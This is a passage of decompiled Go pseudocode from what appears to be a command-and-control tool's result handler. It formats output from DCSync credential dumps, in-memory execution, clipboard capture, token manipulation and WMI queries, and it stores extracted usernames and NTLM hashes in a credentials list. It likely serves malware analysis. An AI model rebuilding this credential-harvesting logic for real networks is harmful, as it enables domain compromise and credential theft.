          else
          {
            *(_QWORD *)(v1800 + 8) = 5;
            if ( dword_B89DB0 != 0 )
            {
              v1447 = *(_BYTE **)v1800;
              *runtime.gcWriteBarrier1() = v1447;
            }
            *(_QWORD *)v1800 = "FALSE";
          }
          goto LABEL_1856;
        }
        if ( (v1439 != 15
           || *(_QWORD *)v1440 != 0x7773736150646162LL
           || *((_DWORD *)v1440 + 2) != 1415869039
           || *((_WORD *)v1440 + 6) != 28009
           || v1440[14] != 101)
          && (v1439 != 10 || *(_QWORD *)v1440 != 0x6F676F4C7473616CLL || *((_WORD *)v1440 + 4) != 26214) )
        {
          if ( v1439 != 9 )
          {
            v1448 = v1439 == 10;
            goto LABEL_1817;
          }
          if ( *(_QWORD *)v1440 != 0x6F676F4C7473616CLL )
          {
            v1448 = false;
            goto LABEL_1817;
          }
          if ( v1440[8] != 110 )
          {
            v1448 = false;
LABEL_1817:
            if ( !v1448 || *(_QWORD *)v1440 != 0x537473614C647770LL || *((_WORD *)v1440 + 4) != 29797 )
            {
              if ( v1439 == 14 )
              {
                if ( *(_QWORD *)v1440 == 0x45746E756F636361LL )
                {
                  if ( *((_DWORD *)v1440 + 2) == 1919512696 )
                  {
                    if ( *((_WORD *)v1440 + 6) == 29541 )
                    {
                      if ( v1801 == 0 )
                        runtime.panicIndex(0, 0, 0);
                      v1450 = *(_QWORD *)(v1800 + 8);
                      v1451 = *(_WORD **)v1800;
                      if ( v1450 == 2 && *v1451 == 12589
                        || v1450 == 10 && *(_QWORD *)v1451 == 0x3237363934393234LL && v1451[4] == 13625 )
                      {
                        *(_QWORD *)(v1800 + 8) = 13;
                        if ( dword_B89DB0 != 0 )
                        {
                          v1452 = *(_BYTE **)v1800;
                          *runtime.gcWriteBarrier1() = v1452;
                        }
                        *(_QWORD *)v1800 = "Never expires";
                      }
                      goto LABEL_1856;
                    }
                    v1453 = false;
                  }
                  else
                  {
                    v1453 = false;
                  }
                }
                else
                {
                  v1453 = false;
                }
              }
              else
              {
                v1453 = v1439 == 2;
              }
              if ( v1453 && *(_WORD *)v1440 == 16961 )
              {
                if ( v1801 == 0 )
                  runtime.panicIndex(0, 0, 0);
                if ( *(_QWORD *)(v1800 + 8) == 1 && **(_BYTE **)v1800 == 48 )
                {
                  *(_QWORD *)(v1800 + 8) = 5;
                  if ( dword_B89DB0 != 0 )
                  {
                    v1454 = *(_BYTE **)v1800;
                    *runtime.gcWriteBarrier1() = v1454;
                  }
                  *(_QWORD *)v1800 = "FALSE";
                }
                else
                {
                  *(_QWORD *)(v1800 + 8) = 4;
                  if ( dword_B89DB0 != 0 )
                  {
                    v1455 = *(_BYTE **)v1800;
                    *runtime.gcWriteBarrier1() = v1455;
                  }
                  *(_QWORD *)v1800 = "TRUE";
                }
                v1439 = 15;
                v1440 = "AccountDisabled";
              }
              goto LABEL_1856;
            }
          }
        }
        if ( v1801 == 0 )
          runtime.panicIndex(0, 0, 0);
        if ( *(_QWORD *)(v1800 + 8) == 1 && **(_BYTE **)v1800 == 48 )
        {
          *(_QWORD *)(v1800 + 8) = 13;
          if ( dword_B89DB0 != 0 )
          {
            v1449 = *(_BYTE **)v1800;
            *runtime.gcWriteBarrier1() = v1449;
          }
          *(_QWORD *)v1800 = "Value not set";
        }
        goto LABEL_1856;
      case 33176LL:
        if ( a7 != 0 )
        {
          v3351 = strings.Split(a6, a7, unk_90EFF0, 1);
          LODWORD(a2) = v3351._1;
          if ( v3351._1 == 0 )
            runtime.panicIndex(0, 0, 0);
          if ( *(_QWORD *)(v3351._0 + 8LL) == 2 )
          {
            k = *(const char **)v3351._0;
            if ( **(_WORD **)v3351._0 == 12849 )
            {
              v2354._0 = "[-] Cannot connect to Domain";
              v2354._1 = 28;
              runtime.deferreturn(
                (unsigned int)"[-] Cannot connect to Domain",
                v3351._1,
                ii,
                a4,
                (_DWORD)k,
                a6,
                a7,
                (_DWORD)a8,
                a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
            if ( *(_WORD *)k == 12593 )
            {
              if ( v3351._1 <= 1u )
                runtime.panicIndex(1, v3351._1, 1);
              v1894 = v3351._1;
              v1926 = ii;
              v2189 = v3351._0;
              v2136 = *(_QWORD *)(v3351._0 + 16LL);
              v1856 = *(_QWORD *)(v3351._0 + 24LL);
              v2355 = 0;
              v433 = runtime.convTstring(v2136, v1856);
              *(_QWORD *)&v2355 = &RTYPE_string;
              *((_QWORD *)&v2355 + 1) = v433;
              v2625 = fmt.Sprintf("[*] DCSync: %s\n========================================|\n", 57, &v2355, 1, 1);
              v2312 = v2625._0;
              v2061 = v2625._1;
              v434 = v2189 + (((2 - v1926) >> 63) & 0x20);
              v2189 = v434;
              v435 = v1894 - 2;
              v1894 -= 2;
              v436 = 0;
              v437 = 0;
              v438 = 1;
              v439 = 0;
              while ( 1 )
              {
                v2024 = v437;
                v2276 = v439;
                if ( v436 >= v435 )
                  break;
                v1382 = v436;
                v1383 = 16 * v436;
                v1384 = *(_QWORD *)(v1383 + v434 + 8);
                v1385 = *(_QWORD *)(v1383 + v434);
                if ( v1384 > 1 )
                {
                  v2086 = v1382;
                  v1810 = v438;
                  v3352 = strings.Split(v1385, v1384, &unk_84BFBA, 1);
                  v2060 = v3352._1;
                  v2311 = v3352._0;
                  v2325 = runtime.makemap_small(v3352._0);
                  v1386 = 0;
                  v1387 = v2024;
                  v1388 = v2276;
                  v1389 = v1810;
                  while ( 1 )
                  {
                    v1814 = v1389;
                    if ( v2060 <= v1386 )
                      break;
                    v2024 = v1387;
                    v2276 = v1388;
                    v1944 = v1386;
                    v3353 = strings.Split(
                              *(_QWORD *)(16 * v1386 + v2311),
                              *(_QWORD *)(16 * v1386 + v2311 + 8),
                              &unk_910A68,
                              1);
                    if ( v3353._1 == 0 )
                      runtime.panicIndex(0, 0, 0);
                    if ( *(_QWORD *)(v3353._0 + 8LL) == 2 )
                    {
                      v1410 = *(_WORD **)v3353._0;
                      if ( **(_WORD **)v3353._0 == 16705 )
                      {
                        v3030 = strings.Join(
                                  (((1 - v1409) >> 63) & 0x10uLL) + v3353._0,
                                  v3353._1 - 1LL,
                                  v1409 - 1,
                                  &unk_910A68,
                                  1);
                        v2358 = 0;
                        *(_QWORD *)&v2357 = &RTYPE_string;
                        *((_QWORD *)&v2357 + 1) = &sObjectRdn;
                        v1433 = runtime.convTstring(v3030._0, v3030._1);
                        *(_QWORD *)&v2358 = &RTYPE_string;
                        *((_QWORD *)&v2358 + 1) = v1433;
                        v3031 = fmt.Sprintf("[+] %-25s: %s\n", 14, &v2357, 2, 2);
                        v3032 = runtime.concatstring2(0, v2276, v2024, v3031._0, v3031._1);
                        v1412 = v3032._0;
                        v1411 = v3032._1;
                        v1413 = v1814;
                      }
                      else
                      {
                        switch ( *v1410 )
                        {
                          case 0x4241:
                            len = v1409 - 1;
                            v2347 = (((1 - v1409) >> 63) & 0x10) + v3353._0;
                            v2084 = v3353._1 - 1LL;
                            v3026 = strings.Join(v2347, v3353._1 - 1LL, v1409 - 1, &unk_910A68, 1);
                            v2358 = 0;
                            *(_QWORD *)&v2357 = &RTYPE_string;
                            *((_QWORD *)&v2357 + 1) = &sSamUsername;
                            v1429 = runtime.convTstring(v3026._0, v3026._1);
                            *(_QWORD *)&v2358 = &RTYPE_string;
                            *((_QWORD *)&v2358 + 1) = v1429;
                            v3027 = fmt.Sprintf("  - %-25s: %s\n", 14, &v2357, 2, 2);
                            v3028 = runtime.concatstring2(0, v2276, v2024, v3027._0, v3027._1);
                            v2276 = v3028._0;
                            v2024 = v3028._1;
                            v3029 = strings.Join(v2347, v2084, len, &unk_910A68, 1);
                            v2350 = runtime.convTstring(v3029._0, v3029._1);
                            v1430 = (_QWORD *)runtime.mapassign_faststr(
                                                &`RTYPE_map[string]interface {}`,
                                                v2325,
                                                "creduser",
                                                8);
                            *v1430 = &RTYPE_string;
                            if ( dword_B89DB0 != 0 )
                            {
                              v1432 = runtime.gcWriteBarrier2();
                              v1431 = v2350;
                              *v1432 = (void *)v2350;
                              v1432[1] = (void *)v1430[1];
                            }
                            else
                            {
                              v1431 = v2350;
                            }
                            v1430[1] = v1431;
                            v1413 = v1814;
                            v1411 = v2024;
                            v1412 = v2276;
                            break;
                          case 0x4341:
                            v3023 = strings.Join(
                                      (((1 - v1409) >> 63) & 0x10uLL) + v3353._0,
                                      v3353._1 - 1LL,
                                      v1409 - 1,
                                      &unk_910A68,
                                      1);
                            v2358 = 0;
                            *(_QWORD *)&v2357 = &RTYPE_string;
                            *((_QWORD *)&v2357 + 1) = &sUserPrincipalN;
                            v1428 = runtime.convTstring(v3023._0, v3023._1);
                            *(_QWORD *)&v2358 = &RTYPE_string;
                            *((_QWORD *)&v2358 + 1) = v1428;
                            v3024 = fmt.Sprintf("  - %-25s: %s\n", 14, &v2357, 2, 2);
                            v3025 = runtime.concatstring2(0, v2276, v2024, v3024._0, v3024._1);
                            v1412 = v3025._0;
                            v1411 = v3025._1;
                            v1413 = v1814;
                            break;
                          case 0x4441:
                            v3020 = strings.Join(
                                      (((1 - v1409) >> 63) & 0x10uLL) + v3353._0,
                                      v3353._1 - 1LL,
                                      v1409 - 1,
                                      &unk_910A68,
                                      1);
                            v2358 = 0;
                            *(_QWORD *)&v2357 = &RTYPE_string;
                            *((_QWORD *)&v2357 + 1) = &off_9118F0;
                            v1427 = runtime.convTstring(v3020._0, v3020._1);
                            *(_QWORD *)&v2358 = &RTYPE_string;
                            *((_QWORD *)&v2358 + 1) = v1427;
                            v3021 = fmt.Sprintf("  - %-25s: %s\n", 14, &v2357, 2, 2);
                            v3022 = runtime.concatstring2(0, v2276, v2024, v3021._0, v3021._1);
                            v1412 = v3022._0;
                            v1411 = v3022._1;
                            v1413 = v1814;
                            break;
                          case 0x4541:
                            v3017 = strings.Join(
                                      (((1 - v1409) >> 63) & 0x10uLL) + v3353._0,
                                      v3353._1 - 1LL,
                                      v1409 - 1,
                                      &unk_910A68,
                                      1);
                            v2358 = 0;
                            *(_QWORD *)&v2357 = &RTYPE_string;
                            *((_QWORD *)&v2357 + 1) = &sPasswordLastCh;
                            v1426 = runtime.convTstring(v3017._0, v3017._1);
                            *(_QWORD *)&v2358 = &RTYPE_string;
                            *((_QWORD *)&v2358 + 1) = v1426;
                            v3018 = fmt.Sprintf("  - %-25s: %s\n", 14, &v2357, 2, 2);
                            v3019 = runtime.concatstring2(0, v2276, v2024, v3018._0, v3018._1);
                            v1412 = v3019._0;
                            v1411 = v3019._1;
                            v1413 = v1814;
                            break;
                          case 0x4641:
                            v3014 = strings.Join(
                                      (((1 - v1409) >> 63) & 0x10uLL) + v3353._0,
                                      v3353._1 - 1LL,
                                      v1409 - 1,
                                      &unk_910A68,
                                      1);
                            v2358 = 0;
                            *(_QWORD *)&v2357 = &RTYPE_string;
                            *((_QWORD *)&v2357 + 1) = &sObjectRid;
                            v1425 = runtime.convTstring(v3014._0, v3014._1);
                            *(_QWORD *)&v2358 = &RTYPE_string;
                            *((_QWORD *)&v2358 + 1) = v1425;
                            v3015 = fmt.Sprintf("  - %-25s: %s\n", 14, &v2357, 2, 2);
                            v3016 = runtime.concatstring2(0, v2276, v2024, v3015._0, v3015._1);
                            v1412 = v3016._0;
                            v1411 = v3016._1;
                            v1413 = v1814;
                            break;
                          case 0x4142:
                            if ( v3353._1 <= 1u )
                              runtime.panicIndex(1, v3353._1, 1);
                            if ( *(_QWORD *)(v3353._0 + 24LL) == 1 )
                            {
                              if ( **(_BYTE **)(v3353._0 + 16LL) == 49 )
                              {
                                v1422 = 4;
                                v1423 = "NTLM";
                              }
                              else
                              {
                                v1422 = 2;
                                v1423 = (char *)&unk_84C017;
                              }
                            }
                            else
                            {
                              v1422 = 2;
                              v1423 = (char *)&unk_84C017;
                            }
                            v2355 = 0;
                            v3011 = runtime.concatstring2(0, v1423, v1422, " Password History:", 18);
                            v1424 = runtime.convTstring(v3011._0, v3011._1);
                            *(_QWORD *)&v2355 = &RTYPE_string;
                            *((_QWORD *)&v2355 + 1) = v1424;
                            v3012 = fmt.Sprintf("[+] %-25s\n", 10, &v2355, 1, 1);
                            v3013 = runtime.concatstring2(0, v2276, v2024, v3012._0, v3012._1);
                            v1412 = v3013._0;
                            v1411 = v3013._1;
                            v1413 = v1814;
                            break;
                          case 0x4242:
                            v3008 = strings.Join(
                                      (((1 - v1409) >> 63) & 0x10uLL) + v3353._0,
                                      v3353._1 - 1LL,
                                      v1409 - 1,
                                      &unk_910A68,
                                      1);
                            v2355 = 0;
                            v1421 = runtime.convTstring(v3008._0, v3008._1);
                            *(_QWORD *)&v2355 = &RTYPE_string;
                            *((_QWORD *)&v2355 + 1) = v1421;
                            v3009 = fmt.Sprintf("  - %s\n", 7, &v2355, 1, 1);
                            v3010 = runtime.concatstring2(0, v2276, v2024, v3009._0, v3009._1);
                            v1412 = v3010._0;
                            v1411 = v3010._1;
                            v1413 = v1814;
                            break;
                          case 0x4342:
                            if ( v3353._1 <= 1u )
                              runtime.panicIndex(1, v3353._1, 1);
                            if ( *(_QWORD *)(v3353._0 + 24LL) == 1 )
                            {
                              if ( **(_BYTE **)(v3353._0 + 16LL) == 49 )
                              {
                                v1414 = 4;
                                v1415 = "NTLM";
                              }
                              else
                              {
                                v1414 = 2;
                                v1415 = (char *)&unk_84C017;
                              }
                            }
                            else
                            {
                              v1414 = 2;
                              v1415 = (char *)&unk_84C017;
                            }
                            v1987 = v1414;
                            v2244 = v1415;
                            len = v1409 - 2;
                            v2347 = (((2 - v1409) >> 63) & 0x20) + v3353._0;
                            v2084 = v3353._1 - 2LL;
                            v3003 = strings.Join(v2347, v3353._1 - 2LL, v1409 - 2, &unk_910A68, 1);
                            str = (uint8 *)v3003._0;
                            v2083 = v3003._1;
                            v2357 = 0;
                            v2358 = 0;
                            v3004 = runtime.concatstring2(0, "Active ", 7, v2244, v1987);
                            v1416 = runtime.convTstring(v3004._0, v3004._1);
                            *(_QWORD *)&v2357 = &RTYPE_string;
                            *((_QWORD *)&v2357 + 1) = v1416;
                            v1417 = runtime.convTstring(str, v2083);
                            *(_QWORD *)&v2358 = &RTYPE_string;
                            *((_QWORD *)&v2358 + 1) = v1417;
                            v3005 = fmt.Sprintf("  - %-25s: %s\n", 14, &v2357, 2, 2);
                            v3006 = runtime.concatstring2(0, v2276, v2024, v3005._0, v3005._1);
                            v2276 = v3006._0;
                            v2024 = v3006._1;
                            v3007 = strings.Join(v2347, v2084, len, &unk_910A68, 1);
                            v2350 = runtime.convTstring(v3007._0, v3007._1);
                            v1418 = (_QWORD *)runtime.mapassign_faststr(
                                                &`RTYPE_map[string]interface {}`,
                                                v2325,
                                                "credpass",
                                                8);
                            *v1418 = &RTYPE_string;
                            if ( dword_B89DB0 != 0 )
                            {
                              v1420 = runtime.gcWriteBarrier2();
                              v1419 = v2350;
                              *v1420 = (void *)v2350;
                              v1420[1] = (void *)v1418[1];
                            }
                            else
                            {
                              v1419 = v2350;
                            }
                            v1418[1] = v1419;
                            v1411 = v2024;
                            v1412 = v2276;
                            v1413 = 1;
                            break;
                          default:
                            v1411 = v2024;
                            v1412 = v2276;
                            v1413 = v1814;
                            break;
                        }
                      }
                    }
                    else
                    {
                      v1411 = v2024;
                      v1412 = v2276;
                      v1413 = v1814;
                    }
                    v1387 = v1411;
                    v1389 = v1413;
                    v1388 = v1412;
                    v1386 = v1944 + 1;
                  }
                  v3002 = runtime.concatstring2(0, v1388, v1387, unk_90EFF0, 1);
                  v2276 = v3002._0;
                  v2024 = v3002._1;
                  v2350 = runtime.convTstring(v2136, v1856);
                  v1390 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v2325, "creddomain", 10);
                  *v1390 = &RTYPE_string;
                  if ( dword_B89DB0 != 0 )
                  {
                    v1392 = runtime.gcWriteBarrier2();
                    v1391 = v2350;
                    *v1392 = (void *)v2350;
                    v1392[1] = (void *)v1390[1];
                  }
                  else
                  {
                    v1391 = v2350;
                  }
                  v1390[1] = v1391;
                  v1393 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v2325, "crednote", 8);
                  *v1393 = &RTYPE_string;
                  if ( dword_B89DB0 != 0 )
                  {
                    v1394 = (void *)v1393[1];
                    *runtime.gcWriteBarrier1() = v1394;
                  }
                  v1393[1] = &sHashesExtracte;
                  `sync.(*Mutex).Lock`(&stru_B898E8);
                  v1395 = qword_B59AD8 + 1;
                  v1396 = qword_B59AD0;
                  if ( qword_B59AE0 < (unsigned __int64)(qword_B59AD8 + 1) )
                  {
                    v1396 = runtime.growslice(1, &`RTYPE_interface {}`);
                    qword_B59AE0 = v1397;
                    if ( dword_B89DB0 != 0 )
                    {
                      v1398 = runtime.gcWriteBarrier2();
                      *v1398 = (void *)v1396;
                      v1398[1] = (void *)qword_B59AD0;
                    }
                    qword_B59AD0 = v1396;
                  }
                  qword_B59AD8 = v1395;
                  v1399 = 16 * (v1395 - 1);
                  *(_QWORD *)(v1396 + v1399) = &`RTYPE_map[string]interface {}`;
                  if ( dword_B89DB0 != 0 )
                  {
                    v1401 = runtime.gcWriteBarrier2();
                    v1400 = v2325;
                    *v1401 = (void *)v2325;
                    v1401[1] = *(void **)(v1396 + v1399 + 8);
                  }
                  else
                  {
                    v1400 = v2325;
                  }
                  *(_QWORD *)(v1396 + v1399 + 8) = v1400;
                  `sync.(*Mutex).Unlock`(&stru_B898E8);
                  v434 = v2189;
                  v435 = v1894;
                  v1382 = v2086;
                  v438 = v1814;
                  v437 = v2024;
                  v439 = v2276;
                }
                v436 = v1382 + 1;
              }
              runtime.newproc(&off_8956C0);
              LODWORD(k) = v2024;
              if ( v2024 > 1 )
              {
                v2354 = runtime.concatstring2(0, v2312, v2061, v2276, v2024);
                runtime.deferreturn(v2354._0, v2354._1, v1402, v1403, v1404, v1405, v1406, v1407, v1408);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
            }
          }
        }
        goto LABEL_1046;
      case 33947LL:
        if ( a7 != 0 )
        {
          v3350 = strings.Split(a6, a7, unk_90EFF0, 1);
          LODWORD(a2) = v3350._1;
          if ( (__int64)v3350._1 >= 2 )
          {
            v2354 = runtime.concatstring5(
                      0,
                      (unsigned int)"[*] File moved: '",
                      17,
                      *(_QWORD *)v3350._0,
                      *(_QWORD *)(v3350._0 + 8LL),
                      (unsigned int)"' => '",
                      6,
                      *(_QWORD *)(v3350._0 + 16LL),
                      *(_QWORD *)(v3350._0 + 24LL),
                      (__int64)&unk_910A60,
                      1);
            runtime.deferreturn(v2354._0, v2354._1, v440, v441, v442, v443, v444, v445, v446);
            result._1 = v2354._1;
            result._0 = v2354._0;
            return result;
          }
        }
        goto LABEL_1046;
      case 34037LL:
        v2354 = runtime.concatstring2(0, "[*] PID (runas): ", 17, a6, a7);
        runtime.deferreturn(v2354._0, v2354._1, v454, v455, v456, v457, v458, v459, v460);
        result._1 = v2354._1;
        result._0 = v2354._0;
        return result;
      case 36077LL:
        if ( a7 == 0 )
          goto LABEL_1046;
        v3349 = strings.Split(a6, a7, &unk_910A68, 1);
        LODWORD(a2) = v3349._1;
        if ( v3349._1 == 0 || *(_QWORD *)(v3349._0 + 8LL) != 2 || **(_WORD **)v3349._0 != 16961 )
          goto LABEL_1046;
        if ( (__int64)v3349._1 <= 1 )
        {
          v2354._0 = "[-] No response from memexec";
          v2354._1 = 28;
          runtime.deferreturn(
            (unsigned int)"[-] No response from memexec",
            v3349._1,
            ii,
            a4,
            (_DWORD)k,
            a6,
            a7,
            (_DWORD)a8,
            a9);
        }
        else
        {
          v2626 = strings.Join(v3349._0 + 16LL, v3349._1 - 1LL, ii - 1, &unk_910A68, 1);
          v2354 = runtime.concatstring2(0, "[*] Response from memexec:\n\n", 28, v2626._0, v2626._1);
          runtime.deferreturn(v2354._0, v2354._1, v447, v448, v449, v450, v451, v452, v453);
        }
        result._1 = v2354._1;
        result._0 = v2354._0;
        return result;
      default:
        goto LABEL_1032;
    }
  }
  switch ( ii )
  {
    case 266LL:
      v2354 = runtime.concatstring3(0, "[*] Uptime: ", 12, a6, a7, " minutes", 8);
      runtime.deferreturn(v2354._0, v2354._1, v73, v74, v75, v76, v77, v78, v79);
      result._1 = v2354._1;
      result._0 = v2354._0;
      return result;
    case 1281LL:
      v2354 = runtime.concatstring2(0, "[*] Clipboard:\n", 15, a6, a7);
      runtime.deferreturn(v2354._0, v2354._1, v66, v67, v68, v69, v70, v71, v72);
      result._1 = v2354._1;
      result._0 = v2354._0;
      return result;
    case 1286LL:
      v2354._0 = "[*] Token reverted";
      v2354._1 = 18;
      runtime.deferreturn((unsigned int)"[*] Token reverted", a2, 1286, a4, (_DWORD)k, a6, a7, (_DWORD)a8, a9);
      result._1 = v2354._1;
      result._0 = v2354._0;
      return result;
    case 1449LL:
      if ( a7 != 0 )
      {
        v3426 = strings.Split(a6, a7, unk_90EFF0, 1);
        LODWORD(a2) = v3426._1;
        if ( (__int64)v3426._1 >= 2 )
        {
          v2354 = runtime.concatstring5(
                    0,
                    (unsigned int)"[*] File copied: '",
                    18,
                    *(_QWORD *)v3426._0,
                    *(_QWORD *)(v3426._0 + 8LL),
                    (unsigned int)"' => '",
                    6,
                    *(_QWORD *)(v3426._0 + 16LL),
                    *(_QWORD *)(v3426._0 + 24LL),
                    (__int64)&unk_910A60,
                    1);
          runtime.deferreturn(v2354._0, v2354._1, v80, v81, v82, v83, v84, v85, v86);
          result._1 = v2354._1;
          result._0 = v2354._0;
          return result;
        }
      }
      goto LABEL_1046;
    case 1547LL:
      v2354 = runtime.concatstring3(0, "[*] Idletime: ", 14, a6, a7, " minutes", 8);
      runtime.deferreturn(v2354._0, v2354._1, v94, v95, v96, v97, v98, v99, v100);
      result._1 = v2354._1;
      result._0 = v2354._0;
      return result;
    case 2310LL:
      if ( a7 <= 1 )
      {
        v2354._0 = "[-] No mounted drives";
        v2354._1 = 21;
        runtime.deferreturn((unsigned int)"[-] No mounted drives", a2, 2310, a4, (_DWORD)k, a6, a7, (_DWORD)a8, a9);
      }
      else
      {
        v2354 = runtime.concatstring2(0, "[*] Mounted drives:\n", 20, a6, a7);
        runtime.deferreturn(v2354._0, v2354._1, v87, v88, v89, v90, v91, v92, v93);
      }
      result._1 = v2354._1;
      result._0 = v2354._0;
      return result;
    case 4946LL:
      if ( a7 <= 1 )
        goto LABEL_1046;
      v3445 = strings.Split(a6, a7, unk_90EFF0, 1);
      LODWORD(a2) = v3445._1;
      if ( (__int64)v3445._1 < 2 )
        goto LABEL_1046;
      v2187 = v3445._0;
      v1892 = v3445._1;
      v2416 = runtime.concatstring3(
                0,
                "[*] Connected to WMI namespace [",
                32,
                *(_QWORD *)v3445._0,
                *(_QWORD *)(v3445._0 + 8LL),
                "]:\n\n",
                4);
      v1744 = (const char *)v2416._0;
      a2 = v2416._1;
      v10 = --v1892;
      ii = 0;
      while ( ii < v10 )
      {
        v2022 = a2;
        v2274 = v1744;
        v1962 = ii;
        v3446 = strings.Split(*(_QWORD *)(16 * ii + v2187 + 16), *(_QWORD *)(16 * ii + v2187 + 24), &unk_84BFBA, 1);
        if ( (__int64)v3446._1 >= 2 )
        {
          v2323 = (_QWORD *)v3446._0;
          v3257 = strings.Join(v3446._0 + 16LL, v3446._1 - 1LL, v1741 - 1, &unk_84BFBA, 1);
          str = (uint8 *)v3257._0;
          v2086 = v3257._1;
          v2357 = 0;
          v2358 = 0;
          v1742 = runtime.convTstring(*v2323, v2323[1]);
          *(_QWORD *)&v2357 = &RTYPE_string;
          *((_QWORD *)&v2357 + 1) = v1742;
          v1743 = runtime.convTstring(str, v2086);
          *(_QWORD *)&v2358 = &RTYPE_string;
          *((_QWORD *)&v2358 + 1) = v1743;
          v3258 = fmt.Sprintf("  - %-45s: %s\n", 14, &v2357, 2, 2);
          v3259 = runtime.concatstring2(0, v2274, v2022, v3258._0, v3258._1);
          v1744 = (const char *)v3259._0;
          a2 = v3259._1;
        }
        else
        {
          a2 = v2022;
          v1744 = v2274;
        }
        ii = v1962 + 1;
        v10 = v1892;
      }
      goto LABEL_1277;
    case 5878LL:
      if ( a7 == 0 )
        goto LABEL_1046;
      v3439 = strings.Split(a6, a7, unk_90EFF0, 1);
      LODWORD(a2) = v3439._1;
      if ( v3439._1 == 0 )
        goto LABEL_1046;
      v1913 = v3439._1;
      v2220 = v3439._0;
      v3440 = strings.Split(*(_QWORD *)v3439._0, *(_QWORD *)(v3439._0 + 8LL), &unk_910A68, 1);
      if ( v3440._1 == 7 )
      {
        v2231 = v3440._0;
        v2358 = 0;
        *(_QWORD *)&v2357 = &RTYPE_string;
        *((_QWORD *)&v2357 + 1) = &off_911110;
        v11 = runtime.convTstring(*(_QWORD *)v3440._0, *(_QWORD *)(v3440._0 + 8LL));
        *(_QWORD *)&v2358 = &RTYPE_string;
        *((_QWORD *)&v2358 + 1) = v11;
        v2417 = fmt.Sprintf("[+] %-50s: %s\n", 14, &v2357, 2, 2);
        v2292 = v2417._0;
        v2040 = v2417._1;
        v2358 = 0;
        *(_QWORD *)&v2357 = &RTYPE_string;
        *((_QWORD *)&v2357 + 1) = &sDnsServers;
        v12 = runtime.convTstring(*(_QWORD *)(v2231 + 16), *(_QWORD *)(v2231 + 24));
        *(_QWORD *)&v2358 = &RTYPE_string;
        *((_QWORD *)&v2358 + 1) = v12;
        v2418 = fmt.Sprintf("[+] %-50s: %s\n", 14, &v2357, 2, 2);
        v2419 = runtime.concatstring2(0, v2292, v2040, v2418._0, v2418._1);
        v1745 = v2419._0;
        v1746 = v2419._1;
        v13 = v2231;
        if ( *(_QWORD *)(v2231 + 40) == 1 )
        {
          v2086 = v2419._1;
          str = (uint8 *)v2419._0;
          v14 = *(_BYTE **)(v2231 + 32);
          switch ( *v14 )
          {
            case '1':
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &off_911130;
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = &off_911140;
              v2426 = fmt.Sprintf("[+] %-50s: %s\n", 14, &v2357, 2, 2);
              v2427 = runtime.concatstring2(0, str, v2086, v2426._0, v2426._1);
              v1745 = v2427._0;
              v1746 = v2427._1;
              v13 = v2231;
              break;
            case '2':
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &off_911130;
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = &off_911150;
              v2424 = fmt.Sprintf("[+] %-50s: %s\n", 14, &v2357, 2, 2);
              v2425 = runtime.concatstring2(0, str, v2086, v2424._0, v2424._1);
              v1745 = v2425._0;
              v1746 = v2425._1;
              v13 = v2231;
              break;
            case '4':
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &off_911130;
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = &off_911160;
              v2422 = fmt.Sprintf("[+] %-50s: %s\n", 14, &v2357, 2, 2);
              v2423 = runtime.concatstring2(0, str, v2086, v2422._0, v2422._1);
              v1745 = v2423._0;
              v1746 = v2423._1;
              v13 = v2231;
              break;
            case '8':
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &off_911130;
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = &off_911170;
              v2420 = fmt.Sprintf("[+] %-50s: %s\n", 14, &v2357, 2, 2);
              v2421 = runtime.concatstring2(0, str, v2086, v2420._0, v2420._1);
              v1745 = v2421._0;
              v1746 = v2421._1;
              v13 = v2231;
              break;
            default:
              break;
          }
        }
        v2040 = v1746;
        v2292 = v1745;
        v2358 = 0;
        *(_QWORD *)&v2357 = &RTYPE_string;
        *((_QWORD *)&v2357 + 1) = &off_911180;
        v15 = runtime.convTstring(*(_QWORD *)(v13 + 48), *(_QWORD *)(v13 + 56));
        *(_QWORD *)&v2358 = &RTYPE_string;
        *((_QWORD *)&v2358 + 1) = v15;
        v2428 = fmt.Sprintf("[+] %-50s: %s\n", 14, &v2357, 2, 2);
        v2429 = runtime.concatstring2(0, v2292, v2040, v2428._0, v2428._1);
        v2292 = v2429._0;
        v2040 = v2429._1;
        if ( *(_QWORD *)(v2231 + 72) == 1 && **(_BYTE **)(v2231 + 64) == 48 )
        {
          *(_QWORD *)&v2357 = &RTYPE_string;
          *((_QWORD *)&v2357 + 1) = &sIpRoutingEnabl;
          *(_QWORD *)&v2358 = &RTYPE_string;
          *((_QWORD *)&v2358 + 1) = &off_9111A0;
          v2430 = fmt.Sprintf("[+] %-50s: %s\n", 14, &v2357, 2, 2);
          v2431 = runtime.concatstring2(0, v2292, v2040, v2430._0, v2430._1);
          v1747 = v2431._0;
          v1748 = v2431._1;
        }
        else
        {
          *(_QWORD *)&v2357 = &RTYPE_string;
          *((_QWORD *)&v2357 + 1) = &sIpRoutingEnabl;
          *(_QWORD *)&v2358 = &RTYPE_string;
          *((_QWORD *)&v2358 + 1) = &off_9111B0;
          v2432 = fmt.Sprintf("[+] %-50s: %s\n", 14, &v2357, 2, 2);
          v2433 = runtime.concatstring2(0, v2292, v2040, v2432._0, v2432._1);
          v1747 = v2433._0;
          v1748 = v2433._1;
        }
        v2040 = v1748;
        v2292 = v1747;
        if ( *(_QWORD *)(v2231 + 88) == 1 && **(_BYTE **)(v2231 + 80) == 48 )
        {
          *(_QWORD *)&v2357 = &RTYPE_string;
          *((_QWORD *)&v2357 + 1) = &sWinsProxyEnabl;
          *(_QWORD *)&v2358 = &RTYPE_string;
          *((_QWORD *)&v2358 + 1) = &off_9111A0;
          v2434 = fmt.Sprintf("[+] %-50s: %s\n", 14, &v2357, 2, 2);
